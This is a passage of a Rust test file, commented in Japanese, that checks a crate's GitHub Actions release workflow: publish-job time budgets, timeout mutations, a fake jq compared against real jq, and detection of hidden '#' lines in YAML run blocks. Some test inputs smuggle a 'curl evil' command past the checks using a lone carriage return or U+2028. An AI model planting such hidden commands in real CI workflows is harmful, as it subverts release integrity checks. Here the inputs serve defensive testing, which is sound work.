                "bash: line 1: /x/cargo: Text file busy".to_string(),
                Err("busy".into()),
            )
        } else {
            (String::new(), Ok(()))
        }
    });
    assert_eq!((r, calls), (Ok(()), 3));
    let mut calls = 0;
    let r: Result<(), String> = retry_on_text_file_busy("busy 以外の失敗", || {
        calls += 1;
        ("::error::other".to_string(), Err("other".into()))
    });
    assert_eq!((r, calls), (Err("other".into()), 1));
}

#[cfg(unix)]
#[test]
#[should_panic(expected = "回とも `Text file busy`（ETXTBSY）で失敗した")]
fn text_file_busy_retry_panics_at_the_limit() {
    retry_on_text_file_busy("上限", || ("Text file busy".to_string(), ()));
}

// ---- codex round 12 の P1: publish ジョブの時間の予算 ----
//
// 公開を始めた後でジョブの上限に達すると、事後照合へ進めず、公開されたかどうかも分からないまま残る。
// 公開より前のステップと `cargo publish` に個別の上限を付け、その合計に事後照合の最悪と余裕を足した値が
// ジョブの `timeout-minutes` に収まることを `check_publish_time_budget` が確かめる。以下の変異は、その
// 個別検査が理由付きで拒否することと、`check_all` が拒否することの両方を確かめる。

/// publish の checkout ステップの見出し行。
const PUBLISH_CHECKOUT_NAME_LINE: &str = "      - name: Checkout\n";

/// 実ファイルの publish ジョブのステップ `name_line` の中の `from` を `to` へ置き換えた全文（ちょうど 1 回）。
fn mutate_publish_step_named(src: &str, name_line: &str, from: &str, to: &str) -> String {
    let (a, b) = step_range_in_job(src, "publish", name_line);
    assert_eq!(src[a..b].matches(from).count(), 1, "{name_line}: {from}");
    let step = src[a..b].replacen(from, to, 1);
    format!("{}{step}{}", &src[..a], &src[b..])
}

#[test]
fn publish_time_budget_fits_the_job_timeout_for_real_file() {
    // 実ファイルの値（release.yml のジョブの timeout-minutes のコメントにある内訳と同じ）。
    let src = read_release_workflow();
    let b = publish_time_budget(&src).unwrap_or_else(|e| panic!("{e}"));
    assert_eq!(
        b,
        PublishTimeBudget {
            job: 45 * 60,
            pre_steps: (3 + 5 + 5 + 2) * 60,
            publish: 600,
            kill_after: 30,
            postcheck: 15 * 30 + 14 * 20,
        }
    );
    assert_eq!(b.total(), 2500);
    check_publish_time_budget(&src).unwrap_or_else(|e| panic!("{e}"));
}

#[test]
fn mutation_removing_publish_timeout_is_rejected_with_reason() {
    // 理由（codex round 12 の P1）: timeout を外す・KILL の猶予を外す・単位を欠く形では、`cargo publish` が
    // 長引いたときにジョブの上限を使い切り、事後照合へ進めない（または上限の秒数を予算に入れられない）。
    let src = read_release_workflow();
    let from = "if timeout --kill-after=30s 600s cargo publish ";
    let reason = "`timeout --kill-after=<秒>s <秒>s` の上限の下で起動されていない";
    for to in [
        "if cargo publish ",
        "if timeout 600s cargo publish ",
        "if timeout --kill-after=30 600s cargo publish ",
        "if timeout --kill-after=30s 600 cargo publish ",
        "if timeout --kill-after=30s 10m cargo publish ",
        "if timeout --kill-after=0s 600s cargo publish ",
        "if env timeout --kill-after=30s 600s cargo publish ",
    ] {
        let m = mutate_publish_step(&src, from, to);
        assert_check_rejects(check_publish_time_budget, &m, reason, to);
        assert_rejected_text(&m, to);
    }
}

#[test]
fn mutation_raising_limits_beyond_the_budget_is_rejected_with_reason() {
    // 理由（codex round 12 の P1）: 公開の上限・KILL の猶予・事後照合の回数・間隔・1 回の取得の上限・前段の
    // ステップの上限のどれかを大きくして合計がジョブの上限を超えると、最悪の場合に事後照合の途中でジョブが
    // 切られる。
    let src = read_release_workflow();
    let reason = "publish の時間の予算がジョブの上限を超える";
    let cases = [
        (
            "cargo publish の上限",
            mutate_publish_step(&src, " 600s cargo publish ", " 1200s cargo publish "),
        ),
        (
            "kill-after",
            mutate_publish_step(&src, "--kill-after=30s ", "--kill-after=300s "),
        ),
        (
            "事後照合の回数",
            mutate_publish_step(
                &mutate_publish_step(
                    &src,
                    "while [ \"${attempt}\" -le 15 ]; do",
                    "while [ \"${attempt}\" -le 30 ]; do",
                ),
                "if [ \"${attempt}\" -lt 15 ]; then",
                "if [ \"${attempt}\" -lt 30 ]; then",
            ),
        ),
        (
            "事後照合の間隔",
            mutate_publish_step(&src, "sleep 20 || true", "sleep 120 || true"),
        ),
        (
            "curl の max-time",
            mutate_publish_step(&src, "--max-time 30 ", "--max-time 120 "),
        ),
        (
            "Setup の上限",
            mutate_publish_step_named(
                &src,
                SETUP_NAME_LINE,
                "        timeout-minutes: 5\n",
                "        timeout-minutes: 15\n",
            ),
        ),
        (
            "ダイジェスト照合の上限",
            mutate_publish_step_named(
                &src,
                PUBLISH_DIGEST_NAME_LINE,
                "        timeout-minutes: 5\n",
                "        timeout-minutes: 15\n",
            ),
        ),
    ];
    for (label, m) in cases {
        assert_ne!(m, src, "{label}");
        assert_check_rejects(check_publish_time_budget, &m, reason, label);
        assert_rejected_text(&m, label);
    }
}

#[test]
fn mutation_removing_step_timeout_minutes_is_rejected_with_reason() {
    // 理由（codex round 12 の P1）: 公開より前のステップ（ネットワークに出る checkout・rustup・パッケージの
    // 作り直し・認証）に上限が無いと、そのステップがジョブの上限を使い切り得るため、予算が保証にならない。
    // 上限に式・0 を書いた形も、予算に入れられないため拒否する。
    let src = read_release_workflow();
    for (name_line, line) in [
        (PUBLISH_CHECKOUT_NAME_LINE, "        timeout-minutes: 3\n"),
        (SETUP_NAME_LINE, "        timeout-minutes: 5\n"),
        (PUBLISH_DIGEST_NAME_LINE, "        timeout-minutes: 5\n"),
        (PUBLISH_AUTH_NAME_LINE, "        timeout-minutes: 2\n"),
    ] {
        let label = name_line.trim();
        let m = mutate_publish_step_named(&src, name_line, line, "");
        assert_check_rejects(
            check_publish_time_budget,
            &m,
            "に `timeout-minutes` が無い",
            label,
        );
        assert_rejected_text(&m, label);
        for to in [
            "        timeout-minutes: ${{ 5 }}\n",
            "        timeout-minutes: 0\n",
            "        timeout-minutes: 2.5\n",
        ] {
            let m = mutate_publish_step_named(&src, name_line, line, to);
            assert_check_rejects(
                check_publish_time_budget,
                &m,
                "`timeout-minutes` が正の整数でない",
                &format!("{label}: {to}"),
            );
            assert_rejected_text(&m, label);
        }
    }
}

#[test]
fn mutation_removing_timeout_precheck_is_rejected_with_reason() {
    // 理由（codex round 12 の P1）: timeout の無い runner では、公開のステップの timeout の起動が失敗して
    // `cargo publish` を動かせないか、上限なしで公開へ進むことになる。認証・公開より前の照合ステップと、
    // 公開のステップの先頭（多層防御）の両方の確認を、それぞれの個別検査が拒否する。
    let src = read_release_workflow();
    let digest_block = "          if ! command -v timeout >/dev/null 2>&1; then\n            echo \"::error::environment error: timeout is not available on this runner. It is required to bound the time of the publish command, so the publish is not started.\"\n            exit 1\n          fi\n";
    let m = mutate_publish_step_named(&src, PUBLISH_DIGEST_NAME_LINE, digest_block, "");
    assert_check_rejects(
        check_publish_postcheck_tools_precheck,
        &m,
        "公開の上限に使う timeout の存在確認が無い",
        "照合ステップの timeout の確認の削除",
    );
    assert_check_rejects(
        check_digest_binding,
        &m,
        "`exit 1` が 6 個（7 個以上必要）",
        "照合ステップの timeout の確認の削除",
    );
    assert_rejected_text(&m, "照合ステップの timeout の確認の削除");
    let publish_block = "          if ! command -v timeout >/dev/null 2>&1; then\n            echo \"::error::environment error: timeout is not available on this runner. The publish command cannot be bounded in time, so the publish is not started.\"\n            exit 1\n          fi\n";
    let m = mutate_publish_step(&src, publish_block, "");
    assert_check_rejects(
        check_published_digest,
        &m,
        "`if ! command -v timeout >/dev/null 2>&1; then` が無い",
        "公開のステップの timeout の確認の削除",
    );
    assert_check_rejects(
        check_publish_command,
        &m,
        "トークンが見える範囲",
        "公開のステップの timeout の確認の削除",
    );
    assert_rejected_text(&m, "公開のステップの timeout の確認の削除");
}

#[test]
fn mutation_lowering_or_removing_job_timeout_is_rejected_with_reason() {
    // 理由（codex round 12 の P1）: ジョブの上限を予算の合計より下げると、最悪の場合に事後照合の途中で
    // ジョブが切られる。ジョブの上限を消すと既定（360 分）になり、予算を確かめられない。
    let src = read_release_workflow();
    let from = "\n    timeout-minutes: 45\n";
    for to in ["\n    timeout-minutes: 40\n", "\n    timeout-minutes: 30\n"] {
        let m = replace_in_job(&src, "publish", from, to);
        assert_check_rejects(
            check_publish_time_budget,
            &m,
            "publish の時間の予算がジョブの上限を超える",
            to,
        );
        assert_rejected_text(&m, to);
    }
    let m = replace_in_job(&src, "publish", from, "\n");
    assert_check_rejects(
        check_publish_time_budget,
        &m,
        "publish ジョブに `timeout-minutes` が無い",
        "ジョブの上限の削除",
    );
    assert_rejected_text(&m, "ジョブの上限の削除");
}

#[test]
fn mutation_final_step_timeout_and_mismatched_retry_counts_are_rejected_with_reason() {
    // 理由（codex round 12 の P1）: 公開と事後照合のステップに上限を付けると、内側の上限と事後照合より先に
    // ステップが切られ得る（ジョブの上限を外側の上限にする）。回数の判定が食い違うと、予算の前提
    // （最後の回は待たない）が崩れる。
    let src = read_release_workflow();
    let m = src.replacen(
        PUBLISH_STEP_NAME_LINE,
        &format!("{PUBLISH_STEP_NAME_LINE}        timeout-minutes: 40\n"),
        1,
    );
    assert_ne!(m, src);
    assert_check_rejects(
        check_publish_time_budget,
        &m,
        "公開と事後照合のステップが `timeout-minutes` を持つ",
        "最後のステップの上限",
    );
    assert_rejected_text(&m, "最後のステップの上限");
    let m = mutate_publish_step(
        &src,
        "if [ \"${attempt}\" -lt 15 ]; then",
        "if [ \"${attempt}\" -lt 16 ]; then",
    );
    assert_check_rejects(
        check_publish_time_budget,
        &m,
        "最後の回で待たない判定（16）が一致しない",
        "回数の食い違い",
    );
    assert_rejected_text(&m, "回数の食い違い");
}

#[cfg(unix)]
#[test]
fn publish_step_stops_before_publish_without_timeout_by_execution() {
    // 公開のステップの先頭の timeout の存在確認（多層防御、codex round 12 の P1）が、timeout の無い PATH で
    // `cargo publish` を呼ばずに固定文の環境エラーで止まることを、実ファイルの本文の実行で確かめる。
    let src = read_release_workflow();
    let script = publish_step_script(&src);
    let case = &PUBLISH_CASES[4];
    assert_eq!(case.cargo_exit, 0, "一致・終了コード 0 のケースを使う");
    let (code, text, cargo_calls) = retry_on_text_file_busy("timeout なし", || {
        let (fixture, mut cmd, log) = publish_case_command(&script, case);
        std::fs::remove_file(fixture.0.join("bin").join("timeout")).expect("偽 timeout の削除");
        let out = cmd.output().expect("bash を起動できない");
        let text = format!(
            "{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        let cargo_calls = count_lines(&log.join("cargo"));
        drop(fixture);
        (text.clone(), (out.status.code(), text, cargo_calls))
    });
    assert_eq!(code, Some(1), "{text}");
    assert!(
        text.contains("::error::environment error: timeout is not available on this runner."),
        "{text}"
    );
    assert!(cargo_calls.is_empty(), "cargo が呼ばれた: {cargo_calls:?}");
    assert!(!text.contains(CARGO_SAW_TOKEN), "{text}");
}

#[test]
fn release_workflow_has_no_comment_lines_in_block_scalars() {
    check_no_comment_lines_in_block_scalars(&read_release_workflow())
        .unwrap_or_else(|e| panic!("{e}"));
}

#[test]
fn mutation_comment_lines_in_block_scalars_are_rejected_with_reason() {
    // 理由（codex round 13 の P0）: 全文固定の照合は `#` 行を除いた本文を比べるため、`run: |` の中の `#` 行は
    // 照合をすり抜ける。GitHub Actions はその行の式も展開し、ヒアドキュメント等ではシェルにとってもデータに
    // なるため、`id-token: write` を持つジョブの実行内容を変えられる。
    let src = read_release_workflow();
    assert!(check_all(&src).is_ok());
    let run_head = "        run: |\n          set -euo pipefail\n          if ! command -v curl >/dev/null 2>&1; then\n";
    let inside = |line: &str| {
        replace_in_job(
            &src,
            "publish",
            run_head,
            &format!("        run: |\n          set -euo pipefail\n{line}          if ! command -v curl >/dev/null 2>&1; then\n"),
        )
    };
    // 前提: 全文固定の照合だけでは、run 本文の `#` 行を検知できない（この検査が唯一の拒否経路）。
    let plain = inside("          # hidden\n");
    assert!(
        check_publish_steps(&plain).is_ok(),
        "全文固定の照合が `#` 行を見ている"
    );
    let inside_reason = "ブロックスカラー（`run: |` 等）の中に `#` 行がある";
    let expr_reason = "`#` 行に `${{` がある";
    let between_reason = "キー以下の字下げの `#` 行がある";
    let char_reason = "改行以外の制御文字か、ASCII のスペース以外の空白類";
    let later = |body: &str| format!("{}\n      - name: later\n{body}", src.trim_end());
    for (label, m, reason) in [
        ("publish の run 本文の `#` 行", plain.clone(), inside_reason),
        (
            "publish の run 本文の深い字下げの `#` 行",
            inside("              # hidden\n"),
            inside_reason,
        ),
        (
            "publish の run 本文の `#` 行の式",
            inside("          # ${{ github.run_id }}\n"),
            expr_reason,
        ),
        (
            "YAML コメントの式",
            replace_in_job(
                &src,
                "publish",
                run_head,
                &format!("        # ${{{{ github.run_id }}}}\n{run_head}"),
            ),
            expr_reason,
        ),
        (
            "run 本文の途中のキー以下の字下げの `#` 行",
            inside("        # hidden\n"),
            between_reason,
        ),
        (
            "run 本文の途中の字下げ 0 の `#` 行",
            inside("# hidden\n"),
            between_reason,
        ),
        ("字下げにタブを含む `#` 行", inside("\t# hidden\n"), char_reason),
        // security-auditor の M1: `str::lines` は単独の `\r` で分けないが、YAML は改行とみなし得る。
        (
            "`#` 行の中の単独の CR",
            inside("          # x\r          curl evil\n"),
            char_reason,
        ),
        (
            "`#` 行の中の U+2028",
            inside("          # x\u{2028}          curl evil\n"),
            char_reason,
        ),
        // M2: `trim_start` は NBSP・全角スペースを落とすが、YAML の字下げにはならない。
        (
            "NBSP で字下げした `#` 行",
            replace_in_job(
                &src,
                "publish",
                run_head,
                &format!("      \u{a0}# hidden\n{run_head}"),
            ),
            char_reason,
        ),
        (
            "全角スペースで字下げした `#` 行",
            replace_in_job(
                &src,
                "publish",
                run_head,
                &format!("\u{3000}# hidden\n{run_head}"),
            ),
            char_reason,
        ),
        // L3: タグ・アンカー付きの指示子もブロックの開始とみなす。
        (
            "タグ付きのブロック",
            later("        run: !!str |\n          # hidden\n          echo\n"),
            inside_reason,
        ),
        (
            "アンカー付きのブロック",
            later("        run: &a |\n          # hidden\n          echo\n"),
            inside_reason,
        ),
        (
            "`|-` のブロック",
            later("        run: |-\n          echo\n          # hidden\n          echo\n"),
            inside_reason,
        ),
        (
            "`>` のブロック",
            later("        run: >\n          # hidden\n          echo\n"),
            inside_reason,
        ),
        (
            "字下げ指示子と末尾コメント付きのブロック",
            later("        run: |2 # 説明\n          # hidden\n          echo\n"),
            inside_reason,
        ),
        (
            "引用符付きのキー",
            later("        \"run\": |\n          # hidden\n          echo\n"),
            inside_reason,
        ),
        (
            "`- run: |` の形",
            format!(
                "{}\n      - run: |\n          # hidden\n          echo\n",
                src.trim_end()
            ),
            inside_reason,
        ),
        (
            "シーケンスの `- | # x`（末尾コメント付き）",
            later("        with:\n          args:\n            - | # x\n              # hidden\n              echo\n"),
            inside_reason,
        ),
        (
            "シーケンスの `- !!str |`（タグ付き）",
            later("        with:\n          args:\n            - !!str |\n              # hidden\n              echo\n"),
            inside_reason,
        ),
        (
            "シーケンスの `- &a |`（アンカー付き）",
            later("        with:\n          args:\n            - &a |\n              # hidden\n              echo\n"),
            inside_reason,
        ),
        (
            "シーケンスの `- |`",
            later("        with:\n          args:\n            - |\n              # hidden\n              echo\n"),
            inside_reason,
        ),
    ] {
        let e = check_no_comment_lines_in_block_scalars(&m).expect_err(label);
        assert!(e.contains(reason), "{label}: 理由が違う: {e}");
        assert!(check_all(&m).is_err(), "{label}: check_all が通った");
    }
    // ブロックの外の YAML コメント（式を含まない）は拒否しない（誤検知しない）。
    for (label, m) in [
        (
            "run の直前の YAML コメント",
            replace_in_job(
                &src,
                "publish",
                run_head,
                &format!("        # 説明\n{run_head}"),
            ),
        ),
        (
            "ブロックの直後の YAML コメント",
            later("        run: |\n          echo\n        # 説明\n      # 説明\n"),
        ),
    ] {
        check_no_comment_lines_in_block_scalars(&m)
            .unwrap_or_else(|e| panic!("{label}: 誤検知: {e}"));
    }
}

#[cfg(unix)]
#[test]
fn fake_jq_matches_real_jq_on_index_fixtures() {
    // 偽 jq（`fake_jq_script`）の出力を、同じ引数・同じ本文の実物の jq と比べる（codex round 13 の P1）。
    // 事後照合の実行テストは偽 jq を使うため、偽物が実物と食い違うとテストが本番の挙動を表さなくなる。
    // CI（`CI` 環境変数あり。GitHub ホステッドランナーは jq を同梱する）では jq が無ければ失敗とし、
    // 手元で jq が無いときだけこの 1 件の実行を見送る（ほかの実行テストは jq に依存しない）。
    let real_jq = std::env::var_os("PATH").and_then(|path| {
        std::env::split_paths(&path)
            .map(|d| d.join("jq"))
            .find(|p| p.is_file())
    });
    let Some(real_jq) = real_jq else {
        assert!(
            std::env::var_os("CI").is_none(),
            "CI で jq が見つからない（偽 jq と実物の差分テストを実行できない）"
        );
        eprintln!("jq が PATH に無いため、偽 jq と実物の差分テストの実行を見送る（CI では必須）");
        return;
    };
    let bash = bash_path();
    let fixture = tool_dir_fixture(&[]);
    let root = &fixture.0;
    let fake = root.join("fake-jq");
    write_executable(&fake, &fake_jq_script(&bash.display().to_string()));
    let other = "{\"name\":\"fandhe-frontend-core\",\"vers\":\"1.2.3-rc.1\",\"deps\":[],\"cksum\":\"dddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddd\",\"features\":{},\"yanked\":false}\n";
    let duplicated = format!("{INDEX_MISMATCH}{INDEX_MATCH}");
    let without_cksum = "{\"name\":\"fandhe-frontend-core\",\"vers\":\"1.2.3\",\"deps\":[],\"features\":{},\"yanked\":false}\n";
    let broken =
        format!("{INDEX_WITHOUT_VERSION}{{\"name\":\"fandhe-frontend-core\",\"vers\":\"1.2.3\"\n");
    // 事後照合の jq は同じ版のレコードを数える（codex round 16 の P1）。1 件で cksum が 64 桁の小文字 16 進のときだけ
    // 値を返し、0 件は空行、それ以外は `invalid`。
    let rec = |vers: &str, cksum: &str| {
        format!(
            "{{\"name\":\"fandhe-frontend-core\",\"vers\":\"{vers}\",\"deps\":[],\"cksum\":{cksum},\"features\":{{}},\"yanked\":false}}\n"
        )
    };
    let a64 = format!("\"{}\"", "a".repeat(64));
    let b64 = format!("\"{}\"", "b".repeat(64));
    let upper = format!("\"{}\"", "A".repeat(64));
    let short = format!("\"{}\"", "a".repeat(63));
    let long = format!("\"{}\"", "a".repeat(65));
    let cases: Vec<(&str, String)> = vec![
        ("一致", INDEX_MATCH.to_string()),
        ("不一致", INDEX_MISMATCH.to_string()),
        ("版が無い", INDEX_WITHOUT_VERSION.to_string()),
        ("別の prerelease 版だけ", other.to_string()),
        ("同じ版が 2 行", duplicated),
        ("cksum が無い", without_cksum.to_string()),
        ("途中で切れた行", broken),
        (
            "重複・両方有効で同じ値",
            format!("{}{}", rec("1.2.3", &a64), rec("1.2.3", &a64)),
        ),
        (
            "重複・有効と空文字列",
            format!("{}{}", rec("1.2.3", &a64), rec("1.2.3", "\"\"")),
        ),
        (
            "重複・有効と別の値",
            format!("{}{}", rec("1.2.3", &a64), rec("1.2.3", &b64)),
        ),
        (
            "重複・空文字列と有効",
            format!("{}{}", rec("1.2.3", "\"\""), rec("1.2.3", &a64)),
        ),
        ("cksum が数値", rec("1.2.3", "123")),
        ("cksum が null", rec("1.2.3", "null")),
        ("cksum が大文字の 16 進", rec("1.2.3", &upper)),
        ("cksum が 63 桁", rec("1.2.3", &short)),
        ("cksum が 65 桁", rec("1.2.3", &long)),
        ("cksum が空文字列", rec("1.2.3", "\"\"")),
        ("他の版だけ（有効な cksum）", rec("1.2.4", &a64)),
        (
            "対象版 1 件と他の版が混在",
            format!(
                "{}{}{}",
                rec("1.2.2", &b64),
                rec("1.2.3", &a64),
                rec("1.2.4", &b64)
            ),
        ),
    ];
    for (idx, (label, body)) in cases.into_iter().enumerate() {
        let file = root.join(format!("index-{idx}.json"));
        write_new(&file, body.as_bytes());
        // 偽 jq は bash にスクリプトとして読ませる（書いた直後のファイルを exec しないので ETXTBSY が起きない）。
        let run = |mut cmd: std::process::Command, what: &str| {
            let out = cmd
                .args(["-rs", "--arg", "v", "1.2.3", POSTCHECK_JQ_FILTER])
                .arg(&file)
                .env_remove("CARGO_REGISTRY_TOKEN")
                .output()
                .unwrap_or_else(|e| panic!("{label}: {what} を起動できない: {e}"));
            (
                out.status.success(),
                String::from_utf8_lossy(&out.stdout).into_owned(),
            )
        };
        let mut fake_cmd = std::process::Command::new(&bash);
        fake_cmd.arg(&fake);
        let (fake_ok, fake_out) = run(fake_cmd, "偽 jq");
        let (real_ok, real_out) = run(std::process::Command::new(&real_jq), "jq");
        assert_eq!(
            (fake_ok, fake_out.as_str()),
            (real_ok, real_out.as_str()),
            "{label}: 偽 jq と実物の jq の結果が違う（左が偽物）"
        );
        // 重複・形式不正は `invalid`、0 件は空行になる（偽物と実物が一致しても、期待の意味が崩れていないことを固定する）。
        let want_out = if label.starts_with("重複") || label.starts_with("cksum が") {
            "invalid\n"
        } else {
            ""
        };
        if !want_out.is_empty() {
            assert_eq!(
                real_out, want_out,
                "{label}: 実物の jq の出力が `invalid` でない"
            );
        }
    }
}

// ---- イシュー #3943: `run` の固定 1 行化と、`tools/ci/` のスクリプトの実ファイルの契約 ----
//
// release.yml の `run:` は、承認 SHA の検証ステップ（checkout より前に走り、スクリプトがまだ存在しないため
// 直書きのまま）を除いて、`bash tools/ci/<name>.sh [固定の引数]` の固定の 1 行にする（`${{` を含まない。
// 処理の本体は `tools/ci/` のスクリプトにあり、独自ロジックを YAML に書かない規約〔.claude/rules/ci.md〕に従う）。
// 既存の検査（ステップ全文・cargo の行・トークン・時間の予算・各変異テスト）は、実ファイルのスクリプトを
// `run: |` の本文へ戻した「展開済みの release.yml」に対して行う（展開は `support/release_scripts.rs`）。
// 本節は生の release.yml とスクリプトの実ファイルそのものを検査する。

/// 生の release.yml の `run:` 行の完全な並び（ジョブ順・ステップ順。字下げ 8）。承認 SHA の検証ステップだけが
/// `run: |`（複数行）で、残りはすべて固定の 1 行。
const EXPECTED_RAW_RUN_LINES: [&str; 22] = [
    // package
    "        run: |",
    "        run: bash tools/ci/release-config-guard.sh",
    "        run: bash tools/ci/release-rustup-setup.sh",
    "        run: bash tools/ci/release-package-digest.sh emit",
    // build
    "        run: |",
    "        run: bash tools/ci/release-config-guard.sh",
    "        run: bash tools/ci/release-rustup-setup.sh",
    "        run: bash tools/ci/release-package-digest.sh extract",
    "        run: bash tools/ci/release-package-build.sh",
    // verify
    "        run: |",
    "        run: bash tools/ci/release-config-guard.sh",
    "        run: bash tools/ci/release-rustup-setup.sh",
    "        run: bash tools/ci/release-verify.sh version-format",
    "        run: bash tools/ci/release-verify.sh cargo-version",
    "        run: bash tools/ci/release-verify.sh published",
    "        run: bash tools/ci/release-verify.sh list",
    "        run: bash tools/ci/release-verify.sh dry-run",
    // publish
    "        run: |",
    "        run: bash tools/ci/release-config-guard.sh",
    "        run: bash tools/ci/release-rustup-setup.sh",
    "        run: bash tools/ci/release-package-digest.sh check",
    "        run: bash tools/ci/release-publish.sh",
];

/// release.yml が呼ぶ新規スクリプト（設定の検査のスクリプトは別の定数と検査で固定済み）。
const NEW_SCRIPTS: [&str; 5] = [
    "release-package-build.sh",
    "release-package-digest.sh",
    "release-publish.sh",
    "release-rustup-setup.sh",
    "release-verify.sh",
];

/// 新規スクリプトの前置き（`#!/usr/bin/env bash` から、ルート確認の直前の空行まで）の全文固定。
/// 役割・呼び出し元のジョブ・前提の説明で、本体（関数・ディスパッチャ・本文）は展開後のステップ全文の固定が、
/// 前置きの形は `release_scripts::parse_script` が固定する。これで各スクリプトの全文が固定される。
const SCRIPT_HEADERS: [(&str, &str); 5] = [
    (
        "release-package-build.sh",
        r###"#!/usr/bin/env bash
# release.yml の build ジョブの最後のステップ「build: 展開したパッケージの検証ビルド」の実装（イシュー #3943、
# codex round 8 の P1）。release-package-digest.sh の `extract` が照合・展開・読み取り専用化した木を、
# 固定パスから再計算して 1 件・ディレクトリ・非シンボリックリンクであることを確かめ直し、`cargo build --locked`
# でパッケージ単体としてビルドする（path 依存は crates.io の版へ解決され、同梱の Cargo.lock を使う）。
#
# 本スクリプトは依存の build.rs・proc-macro を実行する（ビルドコードを動かす唯一のスクリプト）ため、
# build ジョブの最後のステップに置き、後ろに tools/ci のスクリプトを呼ぶステップを置かない
# （ビルドコードは checkout ごとスクリプトを書き換え得る。契約テストが順序を固定する）。
# 限界: 読み取り専用の属性は戻せるため、保証は「照合した .crate から展開した木を入力にビルドを始めた」
# ことまでで、ビルド中の改変の防止ではない。
#
# 前提: 作業ディレクトリはリポジトリルート（承認 SHA の checkout 直下）。本ファイルは `ref: github.sha`
# （`expected_sha` 検証済み）の checkout の一部で、信頼の範囲は同じコミットの release.yml と同じ。
# 入力は step の env（RELEASE_CRATE・CARGO_TARGET_DIR）。
# 本文の全体は workflow_release_expected_sha_contract.rs が固定する。

"###,
    ),
    (
        "release-package-digest.sh",
        r###"#!/usr/bin/env bash
# release.yml の公開物（.crate）のダイジェストに関する 3 つの手順の共通実装（イシュー #3943）。
# `.crate` の生成（`cargo package --no-verify`）・件数の確認・sha256 の計算を 1 つの関数 `package_crate` に
# まとめ、次の 3 つのサブコマンドが共有する。固定の引数 1 つで呼び分ける。
#   emit    package ジョブの「package: パッケージのダイジェスト」。ダイジェストをジョブ出力
#           （GITHUB_OUTPUT）とログへ書く。値の書き手はこのサブコマンドだけ。
#   extract build ジョブの「build: パッケージのダイジェスト照合と展開」。package ジョブの値と照合した
#           .crate そのものを専用ディレクトリへ展開し、読み取り専用にする。
#   check   publish ジョブの「guard: パッケージのダイジェスト照合」。認証より前に、公開に使う
#           パッケージのダイジェストを package ジョブの値と照合する。事後照合が使う curl・jq・timeout の
#           存在も、公開の前に確かめる。
# `--no-verify` のため展開・ビルドを行わず、build.rs も proc-macro も動かない。展開先が既にある場合は
# 消さずに止める（`rm -rf` は使わない）。ダイジェストは秘密ではないため、不一致時は両方の値を表示する。
# 入力は step の env（RELEASE_CRATE・CARGO_TARGET_DIR・EXPECTED_CRATE_SHA256・GITHUB_OUTPUT）から受け取る。
#
# 前提: 作業ディレクトリはリポジトリルート（承認 SHA の checkout 直下）。本ファイルは `ref: github.sha`
# （`expected_sha` 検証済み）の checkout の一部で、信頼の範囲は同じコミットの release.yml と同じ。
# ビルドコードを実行するステップより後には呼ばない（契約テストが順序を固定する）。
# 本文の全体は workflow_release_expected_sha_contract.rs が固定する。

"###,
    ),
    (
        "release-publish.sh",
        r###"#!/usr/bin/env bash
# release.yml の publish ジョブの最後のステップ「publish: cargo publish と公開物のダイジェストの事後照合」の
# 実装（イシュー #3943、codex round 8・10・12 の P1）。`cargo publish` と、公開物の sha256 の sparse index の
# cksum との事後照合を 1 つの手順にまとめる（別のステップに分けると、公開の失敗で照合がスキップされ、
# 公開されたかどうかも分からないまま残る）。
#
# トークン: 短期トークン（CARGO_REGISTRY_TOKEN）は step の env からだけ受け取り、引数には出さず、`set -x` を
# 使わない。トークンを持つ間に動くのは、存在確認・URL の計算・mktemp と、timeout が起動する `cargo publish`
# だけで、その直後（curl・jq を呼ぶ前）に `unset CARGO_REGISTRY_TOKEN` で環境から消す。
# 公開の上限: coreutils の timeout で 600 秒（止まらなければ 30 秒後に KILL）。終了コードは保持され、
# どの終了コードでも事後照合へ進む。exit 0 は cksum が一致し、かつ `cargo publish` が 0 で終わったときだけ。
# 版が index に現れないまま再試行の上限（15 回・20 秒間隔）に達したら、公開結果は未確認である旨の固定文で失敗する。
# sparse index の URL の計算は verify の既公開検証（release-verify.sh の published）と同一で、契約テストが
# 同一性を確かめる。
# 事後照合の jq は `-s` で全行を配列にし、対象版のレコードを数える（codex round 16 の P1）。コマンド置換は末尾の
# 改行を落とすため、行ごとの出力では「先頭が期待値・末尾が空文字列」の重複が期待値だけに見える。0 件は空（再試行）、
# ちょうど 1 件で cksum が 64 桁の小文字 16 進なら値、それ以外は `invalid` を出し、下の形式検査が固定文で失敗させる。
# regex の `test` は oniguruma 無しの jq に依存するため使わない。
#
# 前提: 作業ディレクトリはリポジトリルート。入力は step の env（RELEASE_CRATE・RELEASE_VERSION・
# EXPECTED_CRATE_SHA256・CARGO_REGISTRY_TOKEN・CARGO_TARGET_DIR）。承認 SHA の checkout の一部で、
# 信頼の範囲は同じコミットの release.yml と同じ。publish ジョブにビルドコードを実行するステップは無い。
# 本文の全体は workflow_release_expected_sha_contract.rs が固定する。

"###,
    ),
    (
        "release-rustup-setup.sh",
        r###"#!/usr/bin/env bash
# release.yml の package・build・verify・publish の 4 ジョブが、設定の検査（release-config-guard.sh）の
# 直後に呼ぶ「rustup の確認と toolchain の同期」の共通実装（イシュー #3943、#3925 の方式）。
#
# 可変参照の action は GITHUB_PATH / GITHUB_ENV 経由で後続の cargo を差し替えられるため、共通 action を
# 使わず runner 標準の rustup を直接呼ぶ。rust-toolchain.toml を単一の正として `rustup show` で同期する。
# rustup が無い runner では導入せず、固定文の環境エラーで止める（fail-closed、ネットワーク導入はしない）。
#
# 前提: 作業ディレクトリはリポジトリルート（承認 SHA の checkout 直下）。本ファイルは `ref: github.sha`
# （`expected_sha` 検証済み）の checkout の一部で、信頼の範囲は同じコミットの release.yml と同じ。
# ビルドコードを実行するステップより後には呼ばない（契約テストが順序を固定する）。
# 本文の全体は workflow_release_expected_sha_contract.rs が固定する。

"###,
    ),
    (
        "release-verify.sh",
        r###"#!/usr/bin/env bash
# release.yml の verify ジョブの検査ステップの共通実装（イシュー #3926・#3937・#3940・#3943・#3955）。
# 固定の引数 1 つで 5 つの検査を呼び分ける。入力は step の env（RELEASE_CRATE・RELEASE_VERSION・
# CARGO_TARGET_DIR）から受け取り、失敗は固定文の `::error::` で止める（未検証の入力値を ::error:: 行へ展開しない。
# 展開するのは、version-format を通過した単一行の版だけ）。
#   version-format  「guard: 入力バージョン形式の検証」。単一行の `X.Y.Z[-pre][+build]` 以外を拒否する。
